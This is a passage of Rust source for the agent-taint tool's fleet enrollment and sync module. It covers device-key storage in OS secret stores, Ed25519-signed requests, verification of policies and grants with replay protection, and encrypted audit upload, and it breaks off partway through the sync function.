use std::collections::BTreeSet;
use std::fs;
use std::io::{Read, Seek, SeekFrom, Write};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use anyhow::{Context, Result, bail};
use base64::Engine;
use base64::engine::general_purpose::STANDARD as B64;
use ed25519_dalek::{Signature, Signer, SigningKey, Verifier, VerifyingKey};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::audit::audit_log_path;
use crate::discover::discover_local;
use crate::policy::{Policy, save_policy};
use crate::state::{
    ApprovedGrant, clear_session, load_session, now_unix, save_session, session_file_path,
};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CloudEnrollment {
    pub server: String,
    pub server_pubkey_b64: String,
    pub machine: String,
    pub kind: String,
    /// `"macos-keychain"` | `"systemd-creds"` | `"secret-tool"` | `"file"`
    pub key_backend: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum KeyBackend {
    MacosKeychain,
    SystemdCreds,
    SecretTool,
    File,
}

impl KeyBackend {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::MacosKeychain => "macos-keychain",
            Self::SystemdCreds => "systemd-creds",
            Self::SecretTool => "secret-tool",
            Self::File => "file",
        }
    }

    pub fn parse(s: &str) -> Result<Self> {
        match s.trim() {
            "macos-keychain" => Ok(Self::MacosKeychain),
            "systemd-creds" => Ok(Self::SystemdCreds),
            "secret-tool" => Ok(Self::SecretTool),
            "file" => Ok(Self::File),
            other => bail!("unsupported key_backend '{other}' in cloud.json"),
        }
    }
}

pub fn config_dir_for_policy(policy_path: &Path) -> PathBuf {
    policy_path
        .parent()
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("."))
}

pub fn cloud_config_path(policy_path: &Path) -> PathBuf {
    config_dir_for_policy(policy_path).join("cloud.json")
}

pub fn device_cred_path(config_dir: &Path) -> PathBuf {
    config_dir.join("device.key.cred")
}

pub fn device_file_key_path(config_dir: &Path) -> PathBuf {
    config_dir.join("device.key")
}

pub fn load_enrollment(policy_path: &Path) -> Result<Option<CloudEnrollment>> {
    let path = cloud_config_path(policy_path);
    if !path.exists() {
        return Ok(None);
    }
    let raw = fs::read_to_string(&path)
        .with_context(|| format!("reading enrollment config {}", path.display()))?;
    let cfg: CloudEnrollment = serde_json::from_str(&raw)
        .with_context(|| format!("parsing enrollment config {}", path.display()))?;
    Ok(Some(cfg))
}

fn save_enrollment(policy_path: &Path, cfg: &CloudEnrollment) -> Result<()> {
    let path = cloud_config_path(policy_path);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
        let _ = fs::set_permissions(parent, fs::Permissions::from_mode(0o700));
    }
    fs::write(&path, serde_json::to_vec_pretty(cfg)?)
        .with_context(|| format!("writing {}", path.display()))?;
    let _ = fs::set_permissions(&path, fs::Permissions::from_mode(0o600));
    Ok(())
}

fn sha256_hex(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut out = String::with_capacity(64);
    for b in digest {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

fn generate_ed25519_seed() -> Result<[u8; 32]> {
    let mut f = fs::File::open("/dev/urandom").context("opening /dev/urandom for Ed25519 key")?;
    let mut seed = [0u8; 32];
    f.read_exact(&mut seed)
        .context("reading 32 random bytes from /dev/urandom")?;
    Ok(seed)
}

fn probe_systemd_creds_user() -> bool {
    let Ok(mut child) = Command::new("systemd-creds")
        .args(["encrypt", "--user", "--name=probe", "-", "-"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
    else {
        return false;
    };
    if let Some(mut stdin) = child.stdin.take() {
        let _ = stdin.write_all(b"ok");
    }
    child
        .wait_with_output()
        .is_ok_and(|o| o.status.success() && !o.stdout.is_empty())
}

fn command_exists(bin: &str) -> bool {
    Command::new("sh")
        .args(["-c", &format!("command -v {bin} >/dev/null 2>&1")])
        .status()
        .is_ok_and(|s| s.success())
}

/// Detect the best available OS-native secret storage prerequisite for the device Ed25519 key.
pub fn detect_key_backend(allow_file_key: bool) -> Result<KeyBackend> {
    if cfg!(target_os = "macos") {
        if Path::new("/usr/bin/security").exists() || command_exists("security") {
            return Ok(KeyBackend::MacosKeychain);
        }
        if allow_file_key {
            return Ok(KeyBackend::File);
        }
        bail!(
            "Prerequisite missing: macOS Keychain CLI (`/usr/bin/security`) not found.\n\
             For headless/CI environments without Keychain access, re-run with `--allow-file-key`."
        );
    }

    if probe_systemd_creds_user() {
        return Ok(KeyBackend::SystemdCreds);
    }
    if command_exists("secret-tool") {
        return Ok(KeyBackend::SecretTool);
    }
    if allow_file_key {
        return Ok(KeyBackend::File);
    }
    bail!(
        "Prerequisite missing: no OS-native secret store available for the Ed25519 device key.\n\
         Supported secure backends:\n\
         - Linux (recommended): systemd >= 256 user credentials (`systemd-creds encrypt --user`)\n\
         - Linux desktop: libsecret (`secret-tool` / GNOME Keyring / KWallet)\n\
         - macOS: macOS Keychain (`/usr/bin/security`)\n\
         For containers or minimal headless hosts without systemd-creds/keyring, re-run with `--allow-file-key` \
         (stores a 0600 key file protected by agent-taint's credential denylist)."
    );
}

fn keychain_account(machine: &str) -> String {
    format!("device-key:{machine}")
}

fn store_device_seed(
    backend: KeyBackend,
    config_dir: &Path,
    machine: &str,
    seed: &[u8; 32],
) -> Result<()> {
    fs::create_dir_all(config_dir)?;
    let _ = fs::set_permissions(config_dir, fs::Permissions::from_mode(0o700));
    let seed_b64 = B64.encode(seed);

    match backend {
        KeyBackend::MacosKeychain => {
            // Use `security -i` over stdin so the private seed never appears in process argv.
            let account = keychain_account(machine);
            let mut child = Command::new("/usr/bin/security")
                .arg("-i")
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::piped())
                .spawn()
                .context("executing /usr/bin/security")?;
            if let Some(mut stdin) = child.stdin.take() {
                writeln!(
                    stdin,
                    "add-generic-password -U -s \"agent-taint\" -a \"{account}\" -w \"{seed_b64}\""
                )?;
            }
            let out = child.wait_with_output()?;
            if !out.status.success() {
                bail!(
                    "macOS Keychain store failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
        }
        KeyBackend::SystemdCreds => {
            let dest = device_cred_path(config_dir);
            let mut child = Command::new("systemd-creds")
                .args(["encrypt", "--user", "--name=device_key", "-"])
                .arg(&dest)
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::piped())
                .spawn()
                .context("executing systemd-creds encrypt")?;
            if let Some(mut stdin) = child.stdin.take() {
                stdin.write_all(seed_b64.as_bytes())?;
            }
            let out = child.wait_with_output()?;
            if !out.status.success() {
                bail!(
                    "systemd-creds encrypt failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o600));
        }
        KeyBackend::SecretTool => {
            let account = keychain_account(machine);
            let mut child = Command::new("secret-tool")
                .args([
                    "store",
                    "--label=agent-taint device key",
                    "service",
                    "agent-taint",
                    "account",
                    &account,
                ])
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::piped())
                .spawn()
                .context("executing secret-tool store")?;
            if let Some(mut stdin) = child.stdin.take() {
                stdin.write_all(seed_b64.as_bytes())?;
            }
            let out = child.wait_with_output()?;
            if !out.status.success() {
                bail!(
                    "secret-tool store failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
        }
        KeyBackend::File => {
            let dest = device_file_key_path(config_dir);
            fs::write(&dest, format!("{seed_b64}\n"))
                .with_context(|| format!("writing {}", dest.display()))?;
            fs::set_permissions(&dest, fs::Permissions::from_mode(0o600))?;
        }
    }
    Ok(())
}

fn decode_seed_b64(raw: &str) -> Result<SigningKey> {
    let bytes: [u8; 32] = B64
        .decode(raw.trim())
        .context("decoding base64 device key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("device signing key must be 32 bytes"))?;
    Ok(SigningKey::from_bytes(&bytes))
}

fn load_device_signing_key(
    backend: KeyBackend,
    config_dir: &Path,
    machine: &str,
) -> Result<SigningKey> {
    // Fast-path: when launched by systemd with `LoadCredentialEncrypted=device_key:...`,
    // systemd places the decrypted credential on an ephemeral tmpfs at $CREDENTIALS_DIRECTORY/device_key.
    if let Ok(cred_dir) = std::env::var("CREDENTIALS_DIRECTORY")
        && !cred_dir.is_empty()
    {
        let p = PathBuf::from(cred_dir).join("device_key");
        if p.exists() {
            let raw = fs::read_to_string(&p)
                .with_context(|| format!("reading systemd credential {}", p.display()))?;
            return decode_seed_b64(&raw);
        }
    }

    match backend {
        KeyBackend::MacosKeychain => {
            let account = keychain_account(machine);
            let out = Command::new("/usr/bin/security")
                .args(["find-generic-password", "-s", "agent-taint", "-a", &account, "-w"])
                .output()
                .context("executing /usr/bin/security find-generic-password")?;
            if !out.status.success() {
                bail!(
                    "macOS Keychain lookup failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            decode_seed_b64(&String::from_utf8_lossy(&out.stdout))
        }
        KeyBackend::SystemdCreds => {
            let src = device_cred_path(config_dir);
            let out = Command::new("systemd-creds")
                .args(["decrypt", "--user", "--name=device_key"])
                .arg(&src)
                .arg("-")
                .output()
                .context("executing systemd-creds decrypt")?;
            if !out.status.success() {
                bail!(
                    "systemd-creds decrypt failed for {}: {}",
                    src.display(),
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            decode_seed_b64(&String::from_utf8_lossy(&out.stdout))
        }
        KeyBackend::SecretTool => {
            let account = keychain_account(machine);
            let out = Command::new("secret-tool")
                .args(["lookup", "service", "agent-taint", "account", &account])
                .output()
                .context("executing secret-tool lookup")?;
            if !out.status.success() {
                bail!(
                    "secret-tool lookup failed: {}",
                    String::from_utf8_lossy(&out.stderr).trim()
                );
            }
            decode_seed_b64(&String::from_utf8_lossy(&out.stdout))
        }
        KeyBackend::File => {
            let src = device_file_key_path(config_dir);
            let raw = fs::read_to_string(&src)
                .with_context(|| format!("reading device key {}", src.display()))?;
            decode_seed_b64(&raw)
        }
    }
}

pub struct DeviceAuth<'a> {
    pub machine: &'a str,
    pub signing_key: &'a SigningKey,
}

// The signed messages are a version tag followed by a JSON array of the fields, so no field can run into the
// next one. agent-taint-cloud builds the same strings in `signing.rs`; change both together.

/// Sign an HTTP request as `device:v2:["<METHOD>","<path?query>",<ts>,"<nonce>","<sha256 hex of body>"]`.
/// The server accepts each nonce once.
pub fn sign_device_request(
    sk: &SigningKey,
    method: &str,
    path_and_query: &str,
    timestamp: i64,
    nonce: &str,
    body: &[u8],
) -> String {
    let msg = format!(
        "device:v2:{}",
        json!([
            method.to_ascii_uppercase(),
            path_and_query,
            timestamp,
            nonce,
            sha256_hex(body)
        ])
    );
    B64.encode(sk.sign(msg.as_bytes()).to_bytes())
}

fn random_nonce() -> Result<String> {
    let mut buf = [0u8; 16];
    fs::File::open("/dev/urandom")
        .and_then(|mut f| std::io::Read::read_exact(&mut f, &mut buf))
        .context("reading /dev/urandom for a request nonce")?;
    Ok(buf.iter().map(|b| format!("{b:02x}")).collect())
}

/// Percent-encode a value for use in a URL query, so it is sent (and signed) exactly as written.
fn query_escape(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    for b in value.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

/// A file only this user can read, holding one request header, removed when dropped. curl reads the header
/// from it (`-H @file`), so a bearer token is never on a command line other local users can list.
struct HeaderFile(PathBuf);

impl HeaderFile {
    fn create(header_line: &str) -> Result<Self> {
        use std::os::unix::fs::OpenOptionsExt;
        let dir = std::env::var_os("XDG_RUNTIME_DIR")
            .map(PathBuf::from)
            .filter(|d| d.is_dir())
            .unwrap_or_else(std::env::temp_dir);
        let path = dir.join(format!(
            ".agent-taint-hdr-{}-{}",
            std::process::id(),
            random_nonce()?
        ));
        let mut file = fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .open(&path)
            .with_context(|| format!("creating {}", path.display()))?;
        let guard = Self(path);
        writeln!(file, "{header_line}")?;
        Ok(guard)
    }
}

impl Drop for HeaderFile {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.0);
    }
}

fn default_profile() -> String {
    "default".to_string()
}

#[derive(Debug, Deserialize)]
pub struct SignedPolicyEnvelope {
    #[serde(default = "default_profile")]
    pub profile: String,
    pub version: i64,
    pub updated_at: String,
    pub policy: Value,
    pub signature_b64: String,
}

#[derive(Debug, Deserialize)]
pub struct SignedMcpPinsResponse {
    pub pins: Vec<Value>,
    pub pin_map: Value,
    pub updated_at: String,
    pub signature_b64: String,
}

/// Verify an Ed25519-signed `/api/v1/mcp-pins` catalog from `taintd cloud` and extract `pin_key -> sha256`.
pub fn verify_and_extract_mcp_pins(
    public_key_b64: &str,
    resp: &SignedMcpPinsResponse,
) -> Result<std::collections::BTreeMap<String, String>> {
    let payload_json = serde_json::to_string(&resp.pin_map)
        .context("serializing canonical pin_map payload")?;
    let ok = verify_signed_policy(
        public_key_b64,
        "mcp_pins",
        resp.pins.len() as i64,
        &resp.updated_at,
        &payload_json,
        &resp.signature_b64,
    )?;
    if !ok {
        bail!(
            "REFUSED: Ed25519 signature verification failed for /api/v1/mcp-pins catalog against pinned public key"
        );
    }
    let obj = resp
        .pin_map
        .as_object()
        .context("invalid /api/v1/mcp-pins response: pin_map is not a JSON object")?;
    let mut out = std::collections::BTreeMap::new();
    for (k, v) in obj {
        let sha = v
            .as_str()
            .with_context(|| format!("invalid sha256 value for pin `{k}`"))?;
        out.insert(k.clone(), sha.to_string());
    }
    Ok(out)
}

/// Verify an Ed25519 signature over
/// `policy:v2:["<profile>",<version>,"<updated_at>","<canonical policy json>"]`.
pub fn verify_signed_policy(
    public_key_b64: &str,
    profile: &str,
    version: i64,
    updated_at: &str,
    canonical_policy_json: &str,
    signature_b64: &str,
) -> Result<bool> {
    let pk_bytes: [u8; 32] = B64
        .decode(public_key_b64.trim())
        .context("decoding base64 public key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 public key must be 32 bytes"))?;
    let sig_bytes: [u8; 64] = B64
        .decode(signature_b64.trim())
        .context("decoding base64 signature")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 signature must be 64 bytes"))?;
    let vk = VerifyingKey::from_bytes(&pk_bytes).context("invalid Ed25519 public key")?;
    let sig = Signature::from_bytes(&sig_bytes);
    let msg = format!(
        "policy:v2:{}",
        json!([profile, version, updated_at, canonical_policy_json])
    );
    Ok(vk.verify(msg.as_bytes(), &sig).is_ok())
}

/// `url` is `base` followed by the API path and query; that suffix is what a device signature covers.
fn curl_request(
    method: &str,
    base: &str,
    url: &str,
    token: Option<&str>,
    device_auth: Option<&DeviceAuth<'_>>,
    body: Option<&str>,
) -> Result<String> {
    let path_and_query = url
        .strip_prefix(base)
        .filter(|rest| rest.starts_with('/'))
        .with_context(|| format!("request URL {url} is not under {base}"))?;
    let mut token_header: Option<HeaderFile> = None;
    let mut cmd = Command::new("curl");
    cmd.arg("-sS")
        .arg("--fail-with-body")
        .arg("--max-time")
        .arg("15")
        .arg("-X")
        .arg(method)
        .arg(url);

    if let Some(dev) = device_auth {
        let ts = now_unix() as i64;
        let body_bytes = body.map(|s| s.as_bytes()).unwrap_or(&[]);
        let nonce = random_nonce()?;
        let sig = sign_device_request(
            dev.signing_key,
            method,
            path_and_query,
            ts,
            &nonce,
            body_bytes,
        );
        // Not secrets: each signature is good for this one request, once.
        cmd.arg("-H")
            .arg(format!("X-Taintd-Machine: {}", dev.machine))
            .arg("-H")
            .arg(format!("X-Taintd-Timestamp: {ts}"))
            .arg("-H")
            .arg(format!("X-Taintd-Nonce: {nonce}"))
            .arg("-H")
            .arg(format!("X-Taintd-Signature: {sig}"));
    } else if let Some(tok) = token
        && !tok.is_empty()
    {
        if tok.contains(['\n', '\r']) {
            bail!("bearer token must be a single line");
        }
        let file = HeaderFile::create(&format!("Authorization: Bearer {tok}"))?;
        cmd.arg("-H").arg(format!("@{}", file.0.display()));
        token_header = Some(file);
    }
    if body.is_some() {
        cmd.arg("-H")
            .arg("Content-Type: application/json")
            .arg("--data-binary")
            .arg("@-");
        cmd.stdin(Stdio::piped());
    }
    cmd.stdout(Stdio::piped()).stderr(Stdio::piped());

    let mut child = cmd
        .spawn()
        .context("failed to execute `curl` (required for `agent-taint sync`)")?;
    if let Some(payload) = body
        && let Some(mut stdin) = child.stdin.take()
    {
        stdin.write_all(payload.as_bytes())?;
    }
    let out = child.wait_with_output()?;
    drop(token_header);
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr);
        let stdout = String::from_utf8_lossy(&out.stdout);
        bail!(
            "sync request {method} {url} failed ({}): {}{}",
            out.status,
            stderr.trim(),
            stdout.trim()
        );
    }
    Ok(String::from_utf8_lossy(&out.stdout).to_string())
}

#[derive(Debug, Clone, Deserialize)]
pub struct RemoteGrant {
    pub id: i64,
    #[serde(default)]
    pub machine: String,
    pub session_id: String,
    pub kind: String,
    #[serde(default)]
    pub tool: String,
    pub rule: String,
    #[serde(default)]
    pub target: String,
    pub status: String,
    pub exp_unix: Option<i64>,
    pub nonce: Option<String>,
    pub signature_b64: Option<String>,
}

/// Verify an Ed25519-signed remote approval or taint-clear grant:
/// `grant:v2:[<id>,"<machine>","<session_id>","<kind>","<tool>","<rule>","<target>",<exp_unix>,"<nonce>"]`.
pub fn verify_signed_grant(
    public_key_b64: &str,
    grant: &RemoteGrant,
    now_secs: u64,
) -> Result<bool> {
    if grant.status != "approved" {
        return Ok(false);
    }
    let (Some(exp_unix), Some(nonce), Some(sig_b64)) =
        (grant.exp_unix, grant.nonce.as_deref(), grant.signature_b64.as_deref())
    else {
        return Ok(false);
    };
    if exp_unix <= 0 || (exp_unix as u64) <= now_secs {
        return Ok(false);
    }
    let pk_bytes: [u8; 32] = B64
        .decode(public_key_b64.trim())
        .context("decoding base64 public key")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 public key must be 32 bytes"))?;
    let sig_bytes: [u8; 64] = B64
        .decode(sig_b64.trim())
        .context("decoding base64 grant signature")?
        .try_into()
        .map_err(|_| anyhow::anyhow!("Ed25519 signature must be 64 bytes"))?;
    let vk = VerifyingKey::from_bytes(&pk_bytes).context("invalid Ed25519 public key")?;
    let sig = Signature::from_bytes(&sig_bytes);
    let msg = format!(
        "grant:v2:{}",
        json!([
            grant.id,
            grant.machine,
            grant.session_id,
            grant.kind,
            grant.tool,
            grant.rule,
            grant.target,
            exp_unix,
            nonce
        ])
    );
    Ok(vk.verify(msg.as_bytes(), &sig).is_ok())
}

fn used_grants_path(state_dir: &Path) -> PathBuf {
    state_dir
        .parent()
        .map(|p| p.join("used_grants.json"))
        .unwrap_or_else(|| state_dir.join("used_grants.json"))
}

fn load_used_nonces(state_dir: &Path) -> BTreeSet<String> {
    let path = used_grants_path(state_dir);
    fs::read_to_string(path)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}

fn save_used_nonces(state_dir: &Path, nonces: &BTreeSet<String>) -> Result<()> {
    let path = used_grants_path(state_dir);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
        let _ = fs::set_permissions(parent, fs::Permissions::from_mode(0o700));
    }
    fs::write(&path, serde_json::to_vec_pretty(nonces)?)?;
    let _ = fs::set_permissions(&path, fs::Permissions::from_mode(0o600));
    Ok(())
}

/// Verify and apply a single remote grant to a local session, rejecting replays via `used_grants.json`.
/// Returns `Ok(true)` if the grant was newly applied, `Ok(false)` if invalid/expired/replayed/irrelevant
/// or issued for another machine.
pub fn apply_verified_grant(
    state_dir: &Path,
    public_key_b64: &str,
    machine: &str,
    grant: &RemoteGrant,
    now_secs: u64,
) -> Result<bool> {
    if grant.machine != machine || !verify_signed_grant(public_key_b64, grant, now_secs)? {
        return Ok(false);
    }
    if !session_file_path(state_dir, &grant.session_id).exists() {
        return Ok(false);
    }
    let nonce = grant.nonce.as_deref().unwrap_or("");
    let exp_unix = grant.exp_unix.unwrap_or(0) as u64;

    let mut used = load_used_nonces(state_dir);
    if used.contains(nonce) {
        return Ok(false);
    }

    match grant.kind.as_str() {
        "clear_taint" => {
            clear_session(state_dir, &grant.session_id)?;
        }
        "allow_once" => {
            let mut state = load_session(state_dir, &grant.session_id);
            state.approved_grants.push(ApprovedGrant {
                tool: grant.tool.clone(),
                rule: grant.rule.clone(),
                target: grant.target.clone(),
                exp_unix,
                nonce: nonce.to_string(),
            });
            save_session(state_dir, &state)?;
        }
        _ => return Ok(false),
    }

    used.insert(nonce.to_string());
    save_used_nonces(state_dir, &used)?;
    Ok(true)
}

/// Client-side E2EE encryption for `audit.jsonl`: uses `age` for `age1...` recipients,
/// otherwise `gpg --batch --yes --trust-model always --encrypt --recipient <recipient>`.
pub fn encrypt_for_recipient(plaintext: &[u8], recipient: &str) -> Result<Vec<u8>> {
    use std::io::Write;
    let recipient = recipient.trim();
    if recipient.is_empty() {
        bail!("--encrypt-audit recipient must not be empty");
    }
    let mut cmd = if recipient.starts_with("age1") {
        let mut c = Command::new("age");
        c.args(["-r", recipient]);
        c
    } else {
        let mut c = Command::new("gpg");
        c.args([
            "--batch",
            "--yes",
            "--no-autostart",
            "--trust-model",
            "always",
            "--encrypt",
            "--recipient",
            recipient,
        ]);
        c
    };
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let mut child = cmd.spawn().with_context(|| {
        if recipient.starts_with("age1") {
            "failed to execute `age` (install `age` for age1... E2EE audit encryption)"
        } else {
            "failed to execute `gpg` for E2EE audit encryption"
        }
    })?;
    if let Some(mut stdin) = child.stdin.take() {
        stdin.write_all(plaintext)?;
    }
    let out = child.wait_with_output()?;
    if !out.status.success() {
        bail!(
            "E2EE audit encryption failed ({}): {}",
            out.status,
            String::from_utf8_lossy(&out.stderr).trim()
        );
    }
    Ok(out.stdout)
}

/// Build a privacy-preserving audit event payload for fleet ingestion.
///
/// Privacy directive: never ship free-text tool arguments (`detail`, commands, queries,
/// file paths, or prompts) to a remote control plane. Only structured metadata
/// (`action`, `tool`, `rule`, and `target_host`/`mcp_server`) leaves the endpoint.
fn clean_sync_rule(raw: &str) -> String {
    let mut s = raw.trim();
    if let Some(rest) = s.strip_prefix("agent-taint: BLOCKED ") {
        s = rest;
    } else if let Some(rest) = s.strip_prefix("agent-taint: ") {
        s = rest;
    }
    if let Some(idx) = s.find(" (session `") {
        s = &s[..idx];
    }
    let s = s.trim();
    if let Some(inner) = s.strip_prefix('(').and_then(|x| x.strip_suffix(')')) {
        inner.trim().to_string()
    } else {
        s.to_string()
    }
}

fn build_audit_sync_event(machine: &str, user: &str, v: &Value) -> Value {
    let action = v
        .get("action")
        .or_else(|| v.get("verdict"))
        .or_else(|| v.get("event"))
        .and_then(|x| x.as_str())
        .unwrap_or("AUDIT");
    let target = v
        .get("target_host")
        .or_else(|| v.get("mcp_server"))
        .or_else(|| v.get("host"))
        .and_then(|x| x.as_str())
        .unwrap_or("-");
    let rule = v
        .get("reason")
        .and_then(|x| x.as_str())
        .map(clean_sync_rule)
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "-".to_string());
    json!({
        "machine": machine,
        "user": user,
        "harness": v.get("harness").and_then(|x| x.as_str()).unwrap_or("unknown"),
        "session_id": v.get("session_id").and_then(|x| x.as_str()).unwrap_or("-"),
        "action": action,
        "tool": v.get("tool").and_then(|x| x.as_str()).unwrap_or("-"),
        "rule": rule,
        "target": target,
    })
}

fn hostname_str() -> String {
    std::env::var("HOSTNAME")
        .ok()
        .filter(|s| !s.is_empty())
        .or_else(|| {
            fs::read_to_string("/etc/hostname")
                .ok()
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
        })
        .unwrap_or_else(|| "unknown-host".into())
}

fn audit_offset_path(state_dir: &Path) -> PathBuf {
    state_dir
        .parent()
        .map(|p| p.join("audit_sync.offset"))
        .unwrap_or_else(|| state_dir.join("audit_sync.offset"))
}

fn load_audit_offset(state_dir: &Path) -> u64 {
    fs::read_to_string(audit_offset_path(state_dir))
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0)
}

fn save_audit_offset(state_dir: &Path, offset: u64) -> Result<()> {
    let path = audit_offset_path(state_dir);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
        let _ = fs::set_permissions(parent, fs::Permissions::from_mode(0o700));
    }
    fs::write(&path, format!("{offset}\n"))?;
    let _ = fs::set_permissions(&path, fs::Permissions::from_mode(0o600));
    Ok(())
}

/// Read only complete new lines appended to `audit_path` since `prev_offset`.
/// If the file shrank (rotated/cleared), resets to offset 0.
/// Returns `(lines, new_offset)`.
pub fn read_new_audit_lines(audit_path: &Path, prev_offset: u64) -> Result<(Vec<String>, u64)> {
    if !audit_path.exists() {
        return Ok((Vec::new(), 0));
    }
    let mut f = fs::File::open(audit_path)?;
    let len = f.metadata()?.len();
    let start = if len < prev_offset { 0 } else { prev_offset };
    if len <= start {
        return Ok((Vec::new(), start));
    }
    f.seek(SeekFrom::Start(start))?;
    let mut buf = Vec::with_capacity((len - start) as usize);
    f.read_to_end(&mut buf)?;

    // Only consume up to the last newline so we never split a line currently being written.
    let Some(last_nl) = buf.iter().rposition(|&b| b == b'\n') else {
        return Ok((Vec::new(), start));
    };
    let consumed = (last_nl + 1) as u64;
    let chunk = String::from_utf8_lossy(&buf[..=last_nl]);
    let lines = chunk
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .map(String::from)
        .collect();
    Ok((lines, start + consumed))
}

/// Which signed policy the fleet policy file holds, kept beside it to refuse an older one later.
#[derive(Debug, serde::Serialize, Deserialize)]
struct PolicyMeta {
    profile: String,
    version: i64,
}

fn policy_meta_path(policy_path: &Path) -> PathBuf {
    let name = policy_path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("policy.json");
    policy_path.with_file_name(format!("{name}.version"))
}

fn load_policy_meta(path: &Path) -> Option<PolicyMeta> {
    serde_json::from_slice(&fs::read(path).ok()?).ok()
}

fn save_policy_meta(path: &Path, meta: &PolicyMeta) -> Result<()> {
    fs::write(path, serde_json::to_vec(meta)?).with_context(|| format!("writing {}", path.display()))
}

#[derive(Debug, Deserialize)]
struct EnrollResponse {
    machine: String,
    kind: String,
    profile: String,
    server_pubkey_b64: String,
}

/// Enroll this endpoint with a one-time join token:
/// 1. Verify OS-native secret-store prerequisite (macOS Keychain, Linux `systemd-creds`, `secret-tool`, or `--allow-file-key`).
/// 2. Generate a per-machine Ed25519 keypair.
/// 3. Exchange the one-time join token + public key at `POST /api/v1/enroll`.
/// 4. Store the private seed in OS secret storage and write non-secret `cloud.json`.
pub fn run_enroll(
    server: &str,
    join_token: &str,
    kind: Option<&str>,
    machine_override: Option<&str>,
    policy_path: &Path,
    allow_file_key: bool,
) -> Result<()> {
    let backend = detect_key_backend(allow_file_key)?;
    if backend == KeyBackend::File {
        eprintln!(
            "Warning: using 0600 file key backend (--allow-file-key). Prefer systemd-creds or macOS Keychain where available."
        );
    }

    let base = server.trim_end_matches('/');
    let machine = machine_override
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from)
        .unwrap_or_else(hostname_str);
    let user = std::env::var("USER").unwrap_or_else(|_| "unknown".into());

    let seed = generate_ed25519_seed()?;
    let sk = SigningKey::from_bytes(&seed);
    let pubkey_b64 = B64.encode(sk.verifying_key().to_bytes());

    let payload = json!({
        "join_token": join_token.trim(),
        "machine": machine,
        "user": user,
        "os": std::env::consts::OS,
        "kind": kind,
        "device_pubkey_b64": pubkey_b64,
    });
    let raw = curl_request(
        "POST",
        base,
        &format!("{base}/api/v1/enroll"),
        None,
        None,
        Some(&payload.to_string()),
    )?;
    let resp: EnrollResponse =
        serde_json::from_str(&raw).context("parsing enrollment response")?;

    let config_dir = config_dir_for_policy(policy_path);
    store_device_seed(backend, &config_dir, &resp.machine, &seed)?;

    let cfg = CloudEnrollment {
        server: base.to_string(),
        server_pubkey_b64: resp.server_pubkey_b64,
        machine: resp.machine.clone(),
        kind: resp.kind.clone(),
        key_backend: backend.as_str().to_string(),
    };
    save_enrollment(policy_path, &cfg)?;

    println!(
        "Enrolled '{}' (kind={}, profile={}) with {}",
        resp.machine, resp.kind, resp.profile, base
    );
    println!("  Device key backend : {}", backend.as_str());
    println!(
        "  Enrollment config  : {}",
        cloud_config_path(policy_path).display()
    );
    println!("  Next: run `agent-taint sync --push-discover --push-audit --apply-grants` (no token needed!).");
    if backend == KeyBackend::SystemdCreds {
        println!(
            "  systemd unit tip   : add `LoadCredentialEncrypted=device_key:{}` to your agent-taint-sync.service",
            device_cred_path(&config_dir).display()
        );
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
pub fn run_sync(
    server: Option<&str>,
    pubkey_b64: Option<&str>,
    token: Option<&str>,
    profile: Option<&str>,
    kind: Option<&str>,
    machine_override: Option<&str>,
    policy_path: &Path,
    state_dir: &Path,
    push_discover: bool,
    push_audit: bool,
    encrypt_audit_recipient: Option<&str>,
    apply_grants: bool,
    sync_mcp_pins: bool,
    dry_run: bool,
) -> Result<()> {
    let enrollment = load_enrollment(policy_path)?;
    let (resolved_server, resolved_pubkey, resolved_machine, resolved_kind, device_sk) =
        if let (Some(srv), Some(pk)) = (server, pubkey_b64) {
            let m = machine_override
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(String::from)
                .unwrap_or_else(hostname_str);
            (srv.to_string(), pk.to_string(), m, kind.map(String::from), None)
        } else if let Some(enr) = enrollment {
